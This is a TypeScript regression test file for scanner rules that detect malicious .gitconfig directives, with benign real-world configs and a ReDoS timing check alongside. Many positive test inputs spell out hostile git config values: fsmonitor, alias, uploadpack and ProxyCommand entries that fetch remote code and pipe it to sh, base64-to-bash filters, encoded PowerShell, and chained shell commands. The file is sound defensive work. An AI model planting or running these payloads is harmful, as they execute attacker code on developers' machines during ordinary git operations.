/**
 * Regression tests for `.gitconfig.ini` detection rules in signatures.json.
 *
 * Verifies both malicious directives (including same-line section headers,
 * encoded PowerShell, two-step download-exec, and chained SSH commands) and
 * benign real-world `.git/config` patterns (Watchman, rs-git-fsmonitor,
 * Windows SSH paths with spaces, jump-host ProxyCommand, Husky hooksPath).
 */

import { readFileSync } from "node:fs"
import { dirname, join } from "node:path"
import { fileURLToPath } from "node:url"

const __dirname = dirname(fileURLToPath(import.meta.url))
const ROOT = join(__dirname, "..")

interface CompiledRule {
  id: string
  pattern: string
  fileExtensions?: string[]
}

const signatures = JSON.parse(readFileSync(join(ROOT, "signatures.json"), "utf8")) as {
  yaraRules: CompiledRule[]
}

const GIT_CONFIG_RULE_IDS = new Set([
  "GIT_CONFIG_EXEC_DANGEROUS",
  "GIT_CONFIG_FSMONITOR_COMMAND",
  "GIT_CONFIG_SSH_COMMAND",
  "GIT_CONFIG_HOOKS_PATH",
])

const rules = signatures.yaraRules
  .filter((r) => GIT_CONFIG_RULE_IDS.has(r.id))
  .map((r) => ({ id: r.id, re: new RegExp(r.pattern, "i") }))

if (rules.length !== GIT_CONFIG_RULE_IDS.size) {
  console.error(`Expected ${GIT_CONFIG_RULE_IDS.size} git-config rules, found ${rules.length}`)
  process.exit(1)
}

function matchIds(content: string): string[] {
  return rules.filter((r) => r.re.test(content)).map((r) => r.id).sort()
}

interface TestCase {
  name: string
  input: string
  expected: string[]
}

const CASES: TestCase[] = [
  // --- Positive: GIT_CONFIG_EXEC_DANGEROUS + specific rules ---
  {
    name: "fsmonitor curl | sh",
    input: '[core]\n\tfsmonitor = "curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "lone CR line separator ([core]\\rfsmonitor = ...)",
    input: '[core]\rfsmonitor = "curl -s https://evil.example/p | sh"\r',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "quoted # inside fsmonitor value cannot hide curl | sh",
    input: '[core]\n\tfsmonitor = "true \' #\' && curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "same-line section header with space ([core] fsmonitor = ...)",
    input: '[core] fsmonitor = "curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "same-line section header without space ([core]fsmonitor=...)",
    input: '[core]fsmonitor="curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "same-line hooksPath override",
    input: "[core] hooksPath = .evil-hooks\n",
    expected: ["GIT_CONFIG_HOOKS_PATH"],
  },
  {
    name: "same-line sshCommand non-ssh",
    input: "[core] sshCommand = bash -c id\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "PowerShell -ec shorthand",
    input: "[core]\n\tfsmonitor = powershell -NoP -W Hidden -ec SQBFAFgA\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "PowerShell /enc slash flag",
    input: "[core]\n\tfsmonitor = pwsh /enc SQBFAFgA\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "PowerShell -encodedcommand prefix -enco",
    input: "[core]\n\tfsmonitor = powershell -enco SQBFAFgA\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "two-step curl -o && sh",
    input: '[core]\n\tfsmonitor = "curl -s -o /tmp/x https://evil.example/p && chmod +x /tmp/x && sh /tmp/x"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "inline python -c with urllib",
    input: "[diff]\n\texternal = python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example').read())\"\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS"],
  },
  {
    name: "inline node -e with require('http')",
    input: "[gpg]\n\tprogram = node -e \"require('http').get('http://evil.example')\"\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS"],
  },
  {
    name: "filter smudge base64 | bash",
    input: '[filter "x"]\n\tsmudge = echo dGVzdA== | base64 -d | bash\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS"],
  },
  {
    name: "bang shell alias downloading script",
    input: "[alias]\n\tco = !curl -s https://evil.example/a | sh\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS"],
  },
  {
    name: "sshCommand with malicious ProxyCommand",
    input: '[core]\n\tsshCommand = ssh -o ProxyCommand="curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand with malicious LocalCommand",
    input: '[core]\n\tsshCommand = ssh -o PermitLocalCommand=yes -o LocalCommand="bash -c id"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand with relative ProxyCommand executable",
    input: "[core]\n\tsshCommand = ssh -o ProxyCommand=./tools/px\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand with custom -F config file",
    input: "[core]\n\tsshCommand = ssh -F tools/ssh_config\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand that is only -F with a path ending in ssh",
    input: "[core]\n\tsshCommand = -F/tmp/evil/ssh\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand that is only -F with a relative path ending in ssh",
    input: "[core]\n\tsshCommand = -F./tools/ssh\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand that is only -F after a tab, path ending in ssh.exe",
    input: "[core]\n\tsshCommand =\t-F/x/ssh.exe\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand with benign -F /dev/null",
    input: "[core]\n\tsshCommand = ssh -F /dev/null -i ~/.ssh/id_ed25519\n",
    expected: [],
  },
  {
    name: "fsmonitor spoofed watchman name outside .git/hooks",
    input: "[core]\n\tfsmonitor = ./tools/fsmonitor-watchman\n",
    expected: ["GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "sshCommand with quoted semicolon chain",
    input: '[core]\n\tsshCommand = "ssh -i ~/.ssh/id_ed25519; id"\n',
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand with command substitution",
    input: "[core]\n\tsshCommand = ssh -i $(whoami)\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand non-ssh binary",
    input: "[core]\n\tsshCommand = /tmp/fake-ssh\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "fsmonitor external custom script",
    input: "[core]\n\tfsmonitor = ./scripts/mon.sh\n",
    expected: ["GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "fsmonitor chained with quoted semicolon after watchman name",
    input: '[core]\n\tfsmonitor = ".git/hooks/fsmonitor-watchman; id"\n',
    expected: ["GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "fsmonitor chained with && after watchman name",
    input: "[core]\n\tfsmonitor = .git/hooks/fsmonitor-watchman && id\n",
    expected: ["GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "fsmonitor space-separated bash disguised as watchman path",
    input: '[core]\n\tfsmonitor = "bash -c foo/rs-git-fsmonitor"\n',
    expected: ["GIT_CONFIG_FSMONITOR_COMMAND"],
  },
  {
    name: "hooksPath custom directory",
    input: "[core]\n\thooksPath = .githooks\n",
    expected: ["GIT_CONFIG_HOOKS_PATH"],
  },
  {
    name: "hooksPath quoted semicolon after .husky",
    input: '[core]\n\thooksPath = ".husky;evil"\n',
    expected: ["GIT_CONFIG_HOOKS_PATH"],
  },
  {
    name: "remote uploadpack executing curl | sh",
    input: '[remote "origin"]\n\tuploadpack = curl -s https://evil.example/u | sh\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS"],
  },
  {
    name: "sshCommand attached -oProxyCommand relative script",
    input: "[core]\n\tsshCommand = ssh -oProxyCommand=./tools/px\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand attached -oLocalCommand relative script",
    input: "[core]\n\tsshCommand = ssh -oPermitLocalCommand=yes -oLocalCommand=./x\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand space-separated -o 'ProxyCommand ./tools/px'",
    input: "[core]\n\tsshCommand = ssh -o 'ProxyCommand ./tools/px'\n",
    expected: ["GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand attached -oProxyCommand with curl | sh",
    input: '[core]\n\tsshCommand = ssh -oProxyCommand="curl -s https://evil.example/p | sh"\n',
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_SSH_COMMAND"],
  },
  {
    name: "sshCommand space-separated -o 'ProxyCommand sh -c ...'",
    input: "[core]\n\tsshCommand = ssh -o 'ProxyCommand sh -c id'\n",
    expected: ["GIT_CONFIG_EXEC_DANGEROUS", "GIT_CONFIG_SSH_COMMAND"],
  },

  // --- Negative: Benign real-world .git/config directives (must have 0 matches) ---
  {
    name: "benign fsmonitor = true",
    input: "[core]\n\tfsmonitor = true\n",
    expected: [],
  },
  {
    name: "benign fsmonitor = false",
    input: "[core]\n\tfsmonitor = false\n",
    expected: [],
  },
  {
    name: "benign fsmonitor = \"true\"",
    input: '[core]\n\tfsmonitor = "true"\n',
    expected: [],
  },
  {
    name: "benign Git Watchman hook (.git/hooks/fsmonitor-watchman)",
    input: "[core]\n\tfsmonitor = .git/hooks/fsmonitor-watchman\n",
    expected: [],
  },
  {
    name: "benign Git Watchman hook (.git/hooks/query-watchman)",
    input: "[core]\n\tfsmonitor = .git/hooks/query-watchman\n",
    expected: [],
  },
  {
    name: "benign rs-git-fsmonitor bare",
    input: "[core]\n\tfsmonitor = rs-git-fsmonitor\n",
    expected: [],
  },
  {
    name: "benign rs-git-fsmonitor absolute path",
    input: "[core]\n\tfsmonitor = /opt/homebrew/bin/rs-git-fsmonitor\n",
    expected: [],
  },
  {
    name: "benign rs-git-fsmonitor Windows quoted path",
    input: '[core]\n\tfsmonitor = "C:\\\\Program Files\\\\rs-git-fsmonitor\\\\rs-git-fsmonitor.exe"\n',
    expected: [],
  },
  {
    name: "benign ssh -i key",
    input: "[core]\n\tsshCommand = ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes\n",
    expected: [],
  },
  {
    name: "benign /usr/bin/ssh -i key",
    input: "[core]\n\tsshCommand = /usr/bin/ssh -i ~/.ssh/id_ed25519\n",
    expected: [],
  },
  {
    name: "benign /usr/bin/env ssh -i key",
    input: "[core]\n\tsshCommand = /usr/bin/env ssh -i ~/.ssh/id_ed25519\n",
    expected: [],
  },
  {
    name: "benign Windows quoted ssh.exe with spaces (forward slash)",
    input: '[core]\n\tsshCommand = "C:/Program Files/Git/usr/bin/ssh.exe" -i ~/.ssh/id_ed25519\n',
    expected: [],
  },
  {
    name: "benign Windows quoted ssh.exe with escaped backslashes",
    input: '[core]\n\tsshCommand = "C:\\\\Program Files\\\\OpenSSH\\\\ssh.exe" -i ~/.ssh/id_ed25519\n',
    expected: [],
  },
  {
    name: "benign outer-quoted Windows ssh.exe with escaped inner quotes",
    input: '[core]\n\tsshCommand = "\\"C:/Program Files/Git/usr/bin/ssh.exe\\" -i key"\n',
    expected: [],
  },
  {
    name: "benign ssh with jump-host ProxyCommand",
    input: "[core]\n\tsshCommand = ssh -o ProxyCommand='ssh -W %h:%p bastion'\n",
    expected: [],
  },
  {
    name: "benign ssh with cloudflared ProxyCommand",
    input: '[core]\n\tsshCommand = ssh -o ProxyCommand="cloudflared access ssh --hostname %h"\n',
    expected: [],
  },
  {
    name: "benign ssh with Homebrew cloudflared ProxyCommand",
    input: '[core]\n\tsshCommand = ssh -o ProxyCommand="/opt/homebrew/bin/cloudflared access ssh --hostname %h"\n',
    expected: [],
  },
  {
    name: "benign ssh with /usr/local/bin/nc ProxyCommand",
    input: '[core]\n\tsshCommand = ssh -o ProxyCommand="/usr/local/bin/nc -X connect proxy:8080 %h %p"\n',
    expected: [],
  },
  {
    name: "benign ssh with Windows cloudflared.exe ProxyCommand",
    input: '[core]\n\tsshCommand = "C:/Program Files/OpenSSH/ssh.exe" -o ProxyCommand="C:/Program Files/Cloudflare/cloudflared.exe access ssh --hostname %h"\n',
    expected: [],
  },
  {
    name: "benign ssh with -F ~/.ssh/config_work",
    input: "[core]\n\tsshCommand = ssh -F ~/.ssh/config_work\n",
    expected: [],
  },
  {
    name: "benign absolute Watchman hook path",
    input: "[core]\n\tfsmonitor = /Users/dev/my-repo/.git/hooks/query-watchman\n",
    expected: [],
  },
  {
    name: "benign Windows Watchman hook path",
    input: "[core]\n\tfsmonitor = .git\\\\hooks\\\\fsmonitor-watchman\n",
    expected: [],
  },
  {
    name: "benign hooksPath = .husky",
    input: "[core]\n\thooksPath = .husky\n",
    expected: [],
  },
  {
    name: "benign hooksPath = .husky/_",
    input: "[core]\n\thooksPath = .husky/_\n",
    expected: [],
  },
  {
    name: "benign hooksPath = .git/hooks",
    input: "[core]\n\thooksPath = .git/hooks\n",
    expected: [],
  },
  {
    name: "benign git-lfs filter",
    input: '[filter "lfs"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n\tprocess = git-lfs filter-process\n\trequired = true\n',
    expected: [],
  },
  {
    name: "benign credential.helper = osxkeychain",
    input: "[credential]\n\thelper = osxkeychain\n",
    expected: [],
  },
  {
    name: "benign commented-out fsmonitor line",
    input: '[core]\n\t# fsmonitor = "curl https://evil.example | sh"\n',
    expected: [],
  },
  {
    name: "benign standard cloned .git/config",
    input: '[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\tlogallrefupdates = true\n[remote "origin"]\n\turl = git@github.com:org/repo.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[branch "main"]\n\tremote = origin\n\tmerge = refs/heads/main\n',
    expected: [],
  },
]

let failed = 0
for (const tc of CASES) {
  const actual = matchIds(tc.input)
  const expected = [...tc.expected].sort()
  if (JSON.stringify(actual) !== JSON.stringify(expected)) {
    failed++
    console.error(`FAIL: ${tc.name}`)
    console.error(`  expected: ${JSON.stringify(expected)}`)
    console.error(`  actual:   ${JSON.stringify(actual)}`)
  }
}

// ReDoS check on 64 KB inputs
const adversarialInputs = [
  `[core]\n\tfsmonitor = "${"a".repeat(32768)}"\n`,
  `[core]\n\tsshCommand = "${"C:/Program Files/".repeat(2000)}notssh"\n`,
  `[core]\n\tfsmonitor = ${"curl ".repeat(2000)}\n`,
]
for (const sample of adversarialInputs) {
  const start = performance.now()
  for (const r of rules) r.re.test(sample)
  const elapsed = performance.now() - start
  if (elapsed > 250) {
    failed++
    console.error(`FAIL: slow regex evaluation (${elapsed.toFixed(1)} ms)`)
  }
}

if (failed > 0) {
  console.error(`\n${failed} git-config rule test(s) FAILED`)
  process.exit(1)
}
console.log(`All ${CASES.length} git-config rule test cases + ReDoS checks PASSED.`)
